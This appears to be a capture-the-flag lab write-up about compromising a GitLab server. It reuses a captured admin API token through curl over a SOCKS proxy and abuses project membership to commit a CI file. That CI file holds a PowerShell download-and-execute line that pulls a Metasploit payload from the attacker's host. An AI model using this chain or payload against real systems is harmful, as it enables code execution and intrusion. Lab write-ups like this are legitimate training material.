# 3. 10.9.40.11 (SVC GITLAB RN)

> Imported from `/tmp/opencode/htb_archives/pro/CyberNatic/CyberNatic/4._INCEPTION/4. INCEPTION/3. 10.9.40.11 (SVC_GITLAB_RN).pdf`
> Category: `misc`

## Page 1

3. 10.9.40.11 (SVC_GITLAB_RN)

172.16.255.6 (SVC_GITLAB_RN)

Use the access token we have from the previous box (sgvzNuXEiz48geasgxBD) . Ive created a bash
script for easy access

 #!/bin/bash


 if [[ $1 = "get" ]]
 then
      curl -s --proxy 'socks://10.20.35.1:9000' --header "Authorization:
 Bearer sgvzNuXEiz48geasgxBD" "http://gitlab.inception.local/api/v4${2}"
 elif [[ $1 = "post" ]]
 then
      curl -s -XPOST --proxy 'socks://10.20.35.1:9000' --header
 "Authorization: Bearer sgvzNuXEiz48geasgxBD"
 "http://gitlab.inception.local/api/v4${2}"
 else
      echo "Give first argument"
 fi


Checking the version with the api endpoint /version and i found out that this version (13.2.6) is
vulnerable
Reference: https://about.gitlab.com/releases/2020/08/18/critical-security-release-gitlab-13-2-6-released/




RCE Attemp with Gitlab API

We have permission to create a new account but with lower privilege. The idea is to create a normal
user account and use robert's(admin) account to add our normal account to its newly created project's
repo. Then we can commit .gitlab-ci.yml file to trigger our reverse shell


 ./idek.sh get /users


 Make Repo
 curl -s -XPOST --proxy 'socks://10.20.35.1:9000' --header "Authorization:
 Bearer sgvzNuXEiz48geasgxBD"

## Page 2

"http://gitlab.inception.local/api/v4/projects?
name=testv2&visibility=public" | jq '.id'


Add to repo
curl -s --proxy 'socks://10.20.35.1:9000' --request POST --header
"PRIVATE-TOKEN: sgvzNuXEiz48geasgxBD"
"http://gitlab.inception.local/api/v4/projects/7/members?
user_id=6&access_level=40" | jq '.'


Win ?????????????????
stages: - build build\_job: stage: build tags: - powershell script: - 'iex
((new-object
net.webclient).downloadstring("http://10.10.14.5/cybernetics/cybernetics-
msf-10.10.14.5.ps1"))'


and we have a session in INWEBJW
